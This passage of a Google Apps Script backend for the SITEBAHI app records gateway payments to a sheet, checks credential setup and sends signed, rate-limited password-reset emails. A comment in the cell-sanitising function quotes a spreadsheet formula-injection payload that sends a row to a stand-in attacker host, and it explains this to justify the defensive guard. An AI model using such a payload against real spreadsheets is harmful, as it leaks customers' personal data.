 * the alternative is that the second payment leaves no trace anywhere and is found
 * months later by a customer asking for it back.
 */
function _markPaid(ref, paymentId, paise, attempt) {
  try {
    var lock = LockService.getScriptLock();
    lock.waitLock(20000);
    try {
      var sheet = _salesSheet();
      var row = _saleRow(sheet, ref);
      if (!row) return;
      var status = SALE_COLUMNS.indexOf('status') + 1;
      if (String(sheet.getRange(row, status).getValue()) === 'paid') {
        var dupCol = SALE_COLUMNS.indexOf('dupPaid') + 1;
        var known = String(sheet.getRange(row, SALE_COLUMNS.indexOf('paymentId') + 1).getValue());
        // Same transaction id, or no id to compare: an ordinary repeat poll.
        if (!paymentId || !known || String(paymentId) === known) return;
        var seen = String(sheet.getRange(row, dupCol).getValue() || '');
        if (seen.indexOf(String(paymentId)) >= 0) return;
        sheet.getRange(row, dupCol).setValue(_cell(
          (seen ? seen + ' ' : '') + 'attempt' + (Number(attempt) || 0) + ':' + paymentId +
          ':' + (Number(paise) || 0) / 100, 600));
        return;
      }
      sheet.getRange(row, status).setValue('paid');
      sheet.getRange(row, SALE_COLUMNS.indexOf('paid') + 1).setValue(new Date());
      // From the gateway rather than from a device, so this is belt and braces —
      // but a transaction id is still a string somebody else composed.
      if (paymentId) sheet.getRange(row, SALE_COLUMNS.indexOf('paymentId') + 1).setValue(_cell(paymentId));
      if (attempt) sheet.getRange(row, SALE_COLUMNS.indexOf('attempt') + 1).setValue(Number(attempt));
      if (paise) {
        sheet.getRange(row, SALE_COLUMNS.indexOf('paise') + 1).setValue(paise);
        sheet.getRange(row, SALE_COLUMNS.indexOf('rupees') + 1).setValue(paise / 100);
      }
    } finally {
      lock.releaseLock();
    }
  } catch (err) {
    // The gateway is the record of truth about the money; this tab is a
    // convenience. Never let it break the signed answer the app is waiting for.
  }
}

/** The sheet row number for a reference, or 0. Only the ref column is read. */
function _saleRow(sheet, ref) {
  var last = sheet.getLastRow();
  if (last < 2) return 0;
  var refs = sheet.getRange(2, SALE_COLUMNS.indexOf('ref') + 1, last - 1, 1).getValues();
  for (var i = 0; i < refs.length; i++) {
    if (String(refs[i][0]) === String(ref)) return i + 2;
  }
  return 0;
}

// ---------------------------------------------------------------------------
// the two pages a browser sees
// ---------------------------------------------------------------------------

/**
 * Where the gateway sends the payer's browser once they are finished.
 *
 * READ THIS BEFORE TRUSTING IT: landing here is not evidence of anything. The
 * gateway puts the payer's own browser on this URL, and a payer's browser can be
 * pointed at any URL by anybody. So this page has exactly one job — to stop a
 * person who has just paid real money from staring at a blank tab — and it does
 * not tell the app, the sheet, or this script that a payment happened. The only
 * thing that decides that is ?action=paystatus, which asks the gateway directly
 * and signs its answer. That is why there is no reference in this page's text and
 * nothing here writes to a sheet.
 */
function _donePage(e) {
  var ok = String((e && e.parameter && e.parameter.code) || '').toUpperCase() !== 'FAILED';
  var head = ok ? 'Payment sent' : 'Payment did not go through';
  var body = ok
    ? 'Go back to SITEBAHI. Pro switches on there by itself, usually within a few '
      + 'seconds of the money reaching the account.'
    : 'Nothing was charged. Go back to SITEBAHI and try again, or pay by UPI and '
      + 'type the reference.';
  var html = '<!doctype html><html lang="en"><head><meta charset="utf-8">'
    + '<meta name="viewport" content="width=device-width,initial-scale=1">'
    + '<title>SITEBAHI</title><style>'
    + 'body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;'
    + 'font:16px/1.55 -apple-system,Segoe UI,Roboto,sans-serif;background:#F6F7F9;color:#1B1D22;'
    + 'padding:24px}'
    + '.c{max-width:22rem;text-align:center}'
    + 'h1{font-size:1.35rem;margin:0 0 .6rem}'
    + 'p{margin:0;color:#54596B}'
    + '</style></head><body><div class="c"><h1>' + head + '</h1><p>' + body + '</p></div></body></html>';
  return HtmlService.createHtmlOutput(html)
    .setXFrameOptionsMode(HtmlService.XFrameOptionsMode.DEFAULT);
}

/**
 * Proves the gateway credentials without spending a rupee. Owner key only.
 *
 * The point is the order things are set up in. Credentials are pasted into Script
 * Properties long before anybody buys anything, and the alternative way to find
 * out whether they were pasted correctly is to wait for a real customer and watch
 * them fail. This authenticates — an OAuth token for PhonePe v2, a signed status
 * query for v1, an account read for Razorpay — and reports what came back.
 *
 * It never returns a secret, or any part of one, or its length. `clientId` is
 * echoed with only its first six characters kept, which is enough for the owner to
 * see they pasted the right one of two and useless to anybody else.
 */
/**
 * What this script can actually see in its own Script Properties.
 *
 * WHY IT EXISTS. Setting a property is two text boxes and a Save button, and
 * every way of getting it wrong looks correct afterwards: a trailing space in the
 * name, a newline dragged in with a pasted secret, the second row added but Save
 * pressed before it, the value pasted into the name box. None of it is visible in
 * the UI, and the script's own behaviour barely changes — except that
 * `_signatureOk` sees no secret and starts accepting unsigned events from anyone
 * holding the URL. That is the single worst outcome available here, and it should
 * not take an experiment with a forged request to discover it.
 *
 * WHAT IT WILL NOT DO. It never returns a value, not even a truncated one. A
 * length and a yes/no is enough to tell a missing property from a mistyped one,
 * and a length cannot be replayed. `wasTrimmed`/`nameHadSpace` are reported per
 * property so a paste that _looked_ fine but needed cleaning up is still worth
 * knowing about — `_prop` repairs it, but the sheet's owner may want to fix the
 * source of it too.
 */
/**
 * Whether this endpoint can take a card, a net-banking or an any-UPI-app payment.
 *
 * Asked by the checkout screen before it decides what to draw, with no owner key,
 * and answered with booleans only — see the note at the call site in doGet for why
 * that is safe. `gateway` is the one that decides the screen: true and the payer
 * gets a payment page, false and they get the hand-typed UPI route, which is what
 * every build did before a gateway existed.
 *
 * `signing` is reported separately and it matters as much. With a gateway but no
 * SHARED_SECRET the payer's money moves and Pro does not switch on, because this
 * script cannot sign "that was paid" and the app refuses an unsigned answer. So
 * `gateway` is only true when both are in place: a checkout that takes money and
 * grants nothing is worse than one that asks for a UTR.
 */
function _payReady() {
  var keys = _gwKeys();
  var signing = !!_prop('SHARED_SECRET');
  return _json({
    ok: true,
    gateway: !!keys && signing,
    provider: keys ? keys.provider : null,
    signing: signing,
  });
}

function _propCheck() {
  var raw = PROPS.getProperties() || {};
  var seen = [];
  for (var k in raw) {
    if (!Object.prototype.hasOwnProperty.call(raw, k)) continue;
    var value = String(raw[k]);
    var clean = _prop(k);
    seen.push({
      name: _propKey(k),
      nameHadSpace: _propKey(k) !== k,
      length: clean === null ? 0 : clean.length,
      wasTrimmed: clean !== null && clean !== value,
    });
  }
  seen.sort(function (a, b) { return a.name < b.name ? -1 : 1; });

  var need = ['OWNER_KEY', 'SHARED_SECRET'];
  var missing = [];
  for (var i = 0; i < need.length; i++) {
    if (!_prop(need[i])) missing.push(need[i]);
  }

  var out = { ok: missing.length === 0, properties: seen, missing: missing };
  if (missing.length) {
    out.detail = 'Project Settings > Script Properties: add ' + missing.join(' and ')
      + '. The name must be exactly that, with no space before or after it.';
  }
  // Reported plainly, because "events arrive and nothing complains" is what an
  // unset secret looks like from the outside.
  out.signaturesChecked = !!_prop('SHARED_SECRET');
  out.gatewayConfigured = !!_gwKeys();
  // Whether this script may send email, asked rather than assumed.
  //
  // Reading the quota is the cheapest way to find out: without the mail
  // permission the read itself throws, and with it the number is the second thing
  // the owner wants to know anyway. This is here because "the reset code never
  // arrives" has exactly one likely cause and it is invisible everywhere else —
  // deploying a new version does not ask for a permission the script did not need
  // before, so the owner has to run a function in the editor once and accept it.
  try {
    out.mailQuotaLeft = MailApp.getRemainingDailyQuota();
    out.mailReady = true;
  } catch (err) {
    out.mailReady = false;
    out.mailDetail = 'This script is not yet allowed to send email, so reset codes '
      + 'cannot go out. Open the Apps Script editor, pick any function in the '
      + 'toolbar, press Run, and accept the permission that asks to send email as '
      + 'you. It is asked for once and never again.';
  }
  return _json(out);
}

function _payCheck() {
  var keys = _gwKeys();
  if (!keys) {
    return _json({
      ok: false,
      error: 'no-gateway',
      detail: 'No gateway credentials are set. Add CASHFREE_APP_ID and '
        + 'CASHFREE_SECRET_KEY (or a PhonePe set, or the Razorpay pair) in '
        + 'Project Settings > Script Properties.',
    });
  }

  var out = {
    ok: false,
    provider: keys.provider,
    api: keys.api || 'v1',
    signing: _prop('SHARED_SECRET') ? 'set' : 'MISSING',
  };
  if (keys.provider === 'cashfree') {
    out.env = (_prop('CASHFREE_ENV') || 'live').trim().toLowerCase();
    out.base = _cfBase();
    // Worth showing for the same reason as PhonePe's: this is empty exactly when
    // the script has never been deployed as a web app.
    out.returnUrl = _cfReturn();
  }
  if (keys.provider === 'phonepe') {
    out.env = (_prop('PHONEPE_ENV') || 'live').trim().toLowerCase();
    // Worth showing: PhonePe rejects a create whose redirectUrl is empty, and this
    // is empty exactly when the script has never been deployed as a web app.
    out.redirect = _ppRedirect();
  }
  // Said out loud, because it is the one misconfiguration that produces real
  // money and no Pro: the payment goes through, the app asks for the status, and
  // then refuses to act on an answer this script could not sign.
  if (out.signing === 'MISSING') {
    out.warning = 'SHARED_SECRET is not set, so this script cannot sign "paid" and '
      + 'the app will refuse to activate Pro automatically. Set it to the same '
      + 'value the app was built with.';
  }

  try {
    if (keys.provider === 'cashfree') {
      out.appId = keys.id.substring(0, 8) + '…';
      // Ask about a link that cannot exist. A 404 is the RIGHT answer: it means
      // Cashfree accepted the credentials and then honestly said the link is not
      // there. A 401 or 403 is the credentials being refused, which is the whole
      // question this endpoint exists to answer.
      var probe = UrlFetchApp.fetch(
        _cfBase() + '/links/' + _cfLinkId('paycheck0000000000000000000000000000'),
        { method: 'get', headers: _cfHeaders(keys), muteHttpExceptions: true },
      );
      var code = probe.getResponseCode();
      if (code === 401 || code === 403) {
        out.auth = 'refused-' + code;
        out.error = 'Cashfree refused these keys.';
        out.detail = 'Check CASHFREE_APP_ID and CASHFREE_SECRET_KEY, and that '
          + 'CASHFREE_ENV is "test" for sandbox keys and "live" for production '
          + 'ones — the two sets are not interchangeable.';
        return _json(out);
      }
      out.auth = 'ok';
      out.probe = code === 404 ? 'no-such-link (expected)' : 'answered-' + code;
      out.ok = true;
      return _json(out);
    }

    if (keys.provider === 'phonepe' && keys.api === 'v2') {
      out.clientId = keys.clientId.substring(0, 6) + '…';
      var tok = _pp2Token(keys);
      if (tok.error) {
        out.error = tok.error;
        out.detail = 'PhonePe refused these credentials. Check the client id, the '
          + 'secret, and that PHONEPE_CLIENT_VERSION matches the dashboard — and '
          + 'that PHONEPE_ENV is "test" for a TEST- client id and "live" otherwise.';
        return _json(out);
      }
      // Authenticated. Now prove the checkout host answers too, by asking about an
      // order id that cannot exist. A 4xx here is the RIGHT answer — it means the
      // request was understood and the order genuinely is not there.
      out.auth = 'ok';
      out.checkout = _pp2Status(keys, _ppOrderId('paycheck0000000000000000000000000000', 1))
        ? 'answered' : 'no-such-order (expected)';
      out.ok = true;
      return _json(out);
    }

    if (keys.provider === 'phonepe') {
      out.merchantId = keys.merchantId;
      out.saltIndex = keys.saltIndex;
      var probe = _pp1Status(keys, _ppOrderId('paycheck0000000000000000000000000000', 1));
      // Null is expected and fine: a made-up transaction id is not found. What is
      // being proved is that the host answered a request signed with this salt.
      out.status = probe ? 'answered' : 'no-such-order (expected)';
      out.ok = true;
      out.detail = 'The salt-key API cannot be authenticated without a real order, '
        + 'so this only proves the host is reachable and the request was well formed. '
        + 'A ₹1 test purchase is the real proof.';
      return _json(out);
    }

    out.keyId = keys.id.substring(0, 8) + '…';
    var res = UrlFetchApp.fetch('https://api.razorpay.com/v1/payment_links?count=1', {
      method: 'get',
      headers: { Authorization: _gwAuth(keys) },
      muteHttpExceptions: true,
    });
    out.auth = res.getResponseCode() < 300 ? 'ok' : 'refused-' + res.getResponseCode();
    out.ok = res.getResponseCode() < 300;
    if (!out.ok) out.error = 'Razorpay refused these keys.';
    return _json(out);
  } catch (err) {
    out.error = String(err);
    return _json(out);
  }
}

function _sheet() {
  var ss = SpreadsheetApp.getActiveSpreadsheet();
  var sheet = ss.getSheetByName(SHEET_NAME);
  if (!sheet) {
    sheet = ss.insertSheet(SHEET_NAME);
  }
  if (sheet.getLastRow() === 0) {
    sheet.appendRow(COLUMNS);
    sheet.setFrozenRows(1);
  }
  return sheet;
}

/**
 * HMAC-SHA256 over 'event-v1|' + body, hex, matching eventSignature() in
 * lib/services/events_api.dart. The prefix is what keeps this signature from
 * being interchangeable with an activation code or a coupon tag, which share the
 * same secret.
 */
/**
 * Emails a password-reset code to the address that asked for one.
 *
 * WHY THIS IS HERE AND NOT IN THE APP. "We will email you a code" is a sentence
 * about a server. The app has no server and is not getting one — but the owner
 * already deployed this script for the sales events, and Apps Script can send
 * mail from the owner's own Google account for nothing. So this is the whole
 * backend that sentence needs: about forty lines and no new bill.
 *
 * The code is NOT generated here. The app makes it, stores only its hash, and
 * sends it here to be delivered. That split is what keeps this endpoint dumb: it
 * cannot mint a code, cannot reset anything, and cannot tell whether the address
 * has an account. It puts a six-digit number in a fixed sentence and posts it.
 *
 * WHAT STOPS THIS BEING AN OPEN MAIL RELAY. All four of these matter, because a
 * script that sends mail to any address with any text in it is a spam cannon
 * signed with the owner's own domain reputation:
 *
 *   1. The body is signed with SHARED_SECRET under its own `resetmail-v1|`
 *      prefix, so a signature over an event or a payment cannot be replayed here.
 *   2. Exactly two things from the request reach the message — one address and
 *      six digits — and both are checked against a pattern first. The subject and
 *      the wording are constants in this file. There is no field an attacker can
 *      put a sentence in.
 *   3. The address pattern refuses whitespace, commas, semicolons and angle
 *      brackets, which is what stops a second recipient or a forged header being
 *      smuggled in after the first address.
 *   4. Two rate limits, below.
 *
 * WHY TWO LIMITS. The per-address one protects the person: three codes in half an
 * hour is more than anybody needs, and each new code invalidates the last, so an
 * attacker tapping the button in a loop could otherwise make sure the real owner's
 * code is always the one that was just thrown away. The daily one protects the
 * owner: a consumer Gmail sends about 100 mails a day and that quota is shared
 * with everything else they use it for, so this is capped well under it and the
 * remaining quota is checked before sending rather than after failing.
 */
function _resetMail(e) {
  try {
    var body = (e && e.postData && e.postData.contents) || '';
    if (!body) return _json({ ok: false, error: 'empty body' });
    // Far smaller than the event cap: this body is an address and six digits.
    if (body.length > 1024) return _json({ ok: false, error: 'body too large' });
    var sig = (e && e.parameter && e.parameter.sig) || '';
    if (!_resetSignatureOk(body, sig)) return _json({ ok: false, error: 'bad signature' });

    var req = JSON.parse(body);
    var to = String(req.email || '').trim().toLowerCase();
    var code = String(req.code || '').trim();
    // Deliberately stricter than the RFC. An address this refuses is one a site
    // foreman did not type, and every character class left out of it is one that
    // means something to a mail header.
    if (!/^[A-Za-z0-9._%+\-]{1,64}@[A-Za-z0-9.\-]{1,255}\.[A-Za-z]{2,24}$/.test(to)) {
      return _json({ ok: false, error: 'bad-email' });
    }
    if (!/^\d{6}$/.test(code)) return _json({ ok: false, error: 'bad-code' });

    var cache = CacheService.getScriptCache();
    // The address is keyed by its hash, not by itself. Script cache is not a
    // secret store, and there is no reason for "who asked for a reset" to be
    // legible in it.
    var who = 'rst:' + _shortHash(to);
    var mine = Number(cache.get(who) || 0);
    if (mine >= RESET_MAIL_PER_ADDRESS) {
      return _json({ ok: false, error: 'too-many', retryMinutes: RESET_MAIL_WINDOW_MIN });
    }

    var today = 'rstday:' + Utilities.formatDate(new Date(), 'Etc/GMT', 'yyyyMMdd');
    var all = Number(cache.get(today) || 0);
    if (all >= RESET_MAIL_PER_DAY) return _json({ ok: false, error: 'daily-cap' });
    // Asked, not assumed: the owner's quota is shared with every other thing they
    // use that Google account for, so it can be gone before this cap is reached.
    // Refusing with a reason beats MailApp throwing halfway through.
    if (MailApp.getRemainingDailyQuota() < 2) return _json({ ok: false, error: 'quota' });

    MailApp.sendEmail({
      to: to,
      subject: RESET_MAIL_SUBJECT,
      body: _resetMailText(code),
      // The display name only. `noReply` is deliberately not set: Google supports
      // it for Workspace accounts and not for a consumer Gmail, and the owner's is
      // a consumer Gmail. So the recipient sees "SITEBAHI <the owner's address>",
      // and a locked-out foreman who hits reply reaches a person, which for a
      // business this size is the better failure anyway.
      name: 'SITEBAHI',
    });

    // Counted after the send, so a refused mail does not spend somebody's three
    // attempts. Cache TTL is the window: it expires on its own and there is
    // nothing to clean up.
    cache.put(who, String(mine + 1), RESET_MAIL_WINDOW_MIN * 60);
    // 21600 s is the longest TTL the cache accepts, so the daily counter is
    // renewed at each write rather than set once. The date is in the key, so the
    // count still cannot carry over into tomorrow.
    cache.put(today, String(all + 1), 21600);
    return _json({ ok: true });
  } catch (err) {
    // Never the raw exception: MailApp puts the recipient address in some of its
    // messages, and this reply goes back over the wire to whoever asked.
    //
    // But one cause is worth separating, because it is the one that will happen
    // and the one nobody guesses. Adding MailApp to this script changed the
    // permissions it needs, and Apps Script does NOT ask for the new one when a
    // version is deployed — the owner has to run a function in the editor once
    // and accept "Send email as you". Until they do, every send throws here, and
    // a flat 'send-failed' sends them looking at their mail quota, their address
    // regex and their deployment settings, none of which are the problem.
    var why = String((err && err.message) || err || '');
    if (/permission|authoriz|scope/i.test(why)) {
      return _json({ ok: false, error: 'not-authorized' });
    }
    return _json({ ok: false, error: 'send-failed' });
  }
}

var RESET_MAIL_PER_ADDRESS = 3;
var RESET_MAIL_WINDOW_MIN = 30;
/** Well under a consumer Gmail's ~100/day, which is shared with the owner's own use. */
var RESET_MAIL_PER_DAY = 40;
var RESET_MAIL_SUBJECT = 'Your password reset code';

/**
 * The message. A constant with one hole in it, and the hole takes six digits that
 * have already been checked against /^\d{6}$/.
 *
 * Plain text on purpose. An HTML mail from a brand-new sender, containing a
 * number and nothing else, is what every phishing filter is trained on.
 */
function _resetMailText(code) {
  return 'Somebody asked to reset the SITEBAHI password for this '
    + 'email address.\n\n'
    + 'Your code is: ' + code + '\n\n'
    + 'Type it into the app to choose a new password. It stops working in 30 '
    + 'minutes, and asking for another code cancels this one.\n\n'
    + 'If this was not you, nothing has happened yet and you can ignore this '
    + 'message. Your password has not changed.\n';
}

/** Its own prefix, so no other signature this secret makes can send mail. */
function _resetSignatureOk(body, sig) {
  var secret = _prop('SHARED_SECRET') || '';
  // Unlike an event, this is NOT waved through on a script with no secret. An
  // unsigned event costs the owner a junk row they can delete; an unsigned mail
  // endpoint costs them their sending reputation and their daily quota.
  if (!secret) return false;
  if (!sig) return false;
  var bytes = Utilities.computeHmacSha256Signature('resetmail-v1|' + body, secret);
  var hex = bytes.map(function (b) {
    return ('0' + (b & 0xff).toString(16)).slice(-2);
  }).join('');
  return _equal(hex, String(sig).toLowerCase());
}

/** Eight hex characters of SHA-256 — enough to key a cache, not enough to reverse. */
function _shortHash(s) {
  var bytes = Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, String(s));
  var hex = '';
  for (var i = 0; i < 4; i++) hex += ('0' + (bytes[i] & 0xff).toString(16)).slice(-2);
  return hex;
}

function _signatureOk(body, sig) {
  var secret = _prop('SHARED_SECRET') || '';
  if (!secret) return true; // not configured yet — see the note at the top
  if (!sig) return false;
  var bytes = Utilities.computeHmacSha256Signature('event-v1|' + body, secret);
  var hex = bytes.map(function (b) {
    return ('0' + (b & 0xff).toString(16)).slice(-2);
  }).join('');
  return _equal(hex, String(sig).toLowerCase());
}

/**
 * Makes one attacker-controlled string safe to put in a cell.
 *
 * THE HOLE THIS CLOSES, because it is not obvious and it is the worst one in this
 * file. Every string written to the sheet came from a device: a sign-up name, an
 * email, a UTR, a coupon code. `appendRow` writes a string the way typing it
 * would, so a value that *starts* with `=` is stored as a live formula. Someone
 * who signs up as
 *
 *     =IMPORTDATA("https://evil.example/c?x="&TEXTJOIN(",",1,A2:N2))
 *
 * has not attacked this script — it does exactly what it was asked. They have
 * attacked the owner, who opens their own spreadsheet a week later, at which
 * point Google's servers fetch that URL and hand a stranger the row: name, email,
 * phone, what was paid. The owner sees a blank-looking cell. Nothing in the app,
 * the signature check or the sheet's permissions stops it, because the payload is
 * a perfectly ordinary signed event from a real install.
 *
 * `IMPORTDATA`, `IMPORTXML`, `IMPORTRANGE` and `IMAGE` all fetch a URL, and
 * `HYPERLINK` waits for one click. So the leading character is what matters, not
 * the function name, and the guard is the one Sheets itself documents: a leading
 * apostrophe makes the rest literal text. It does not show in a cell, it survives
 * a CSV or XLSX download of the sheet — which is where the same trick is aimed at
 * Excel — and it is visible in the formula bar, so an owner reading a row sees
 * what the person actually typed.
 *
 * Also caps the length, because the other thing a device can do to a sheet is
 * make it enormous: a cell holds 50,000 characters and a POST body can carry
 * plenty of them, several hundred times a day, until the sheet is too slow to
 * open. And strips control characters, which serve no purpose in a name and can
 * make one row look like several.
 */
function _cell(v, max) {
  if (v === undefined || v === null) return '';
  // A date is passed through so the sheet keeps it as a date and can sort on it.
  // Checked by tag rather than with `instanceof Date`, which is false for a Date
  // made in another JavaScript realm — that is exactly the case in selftest.js,
  // where the script runs inside a `vm` context, and the check would have silently
  // turned every timestamp into a string there while working in production.
  if (typeof v === 'number' || typeof v === 'boolean') return v;
  if (Object.prototype.toString.call(v) === '[object Date]') return v;
  var s = String(v).replace(/[\x00-\x1f\x7f]/g, '');
  var cap = max || 300;
  if (s.length > cap) s = s.substring(0, cap) + '…';
  // Leading whitespace first: " =1+1" is still a formula to Sheets, and a tab or
  // a newline in front of it would hide the guard from the test below.
  if (/^[\s]*[=+\-@]/.test(s)) return "'" + s;
  return s;
}

/** Constant-time-ish compare, so a wrong key cannot be guessed a byte at a time. */
function _equal(a, b) {
  a = String(a); b = String(b);
  if (a.length !== b.length) return false;
  var diff = 0;
  for (var i = 0; i < a.length; i++) diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return diff === 0;
}

/**
 * Apps Script cannot set an HTTP status code on a ContentService response: every
 * reply it composes is a 200. So the two directions signal failure differently,
 * and the difference is deliberate.
 *
 * A GET answers 200 with `{ok:false, error:...}`, and Master admin reads that
 * body — "refused" has to reach the owner as "that key was refused", which is a
 * different problem from "nobody has signed up yet" and must not look the same.
 *
 * A POST that cannot be accepted THROWS. That is the only way to make Apps
 * Script emit a real 500, and a 500 is what makes the device keep the row and
 * try again later. Answering 200 to a rejected event would tell the phone it had
 * been delivered, and the event would be gone for good.
 */
function _json(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj))
    .setMimeType(ContentService.MimeType.JSON);
}

function _reject(message) {
  throw new Error(message);
}
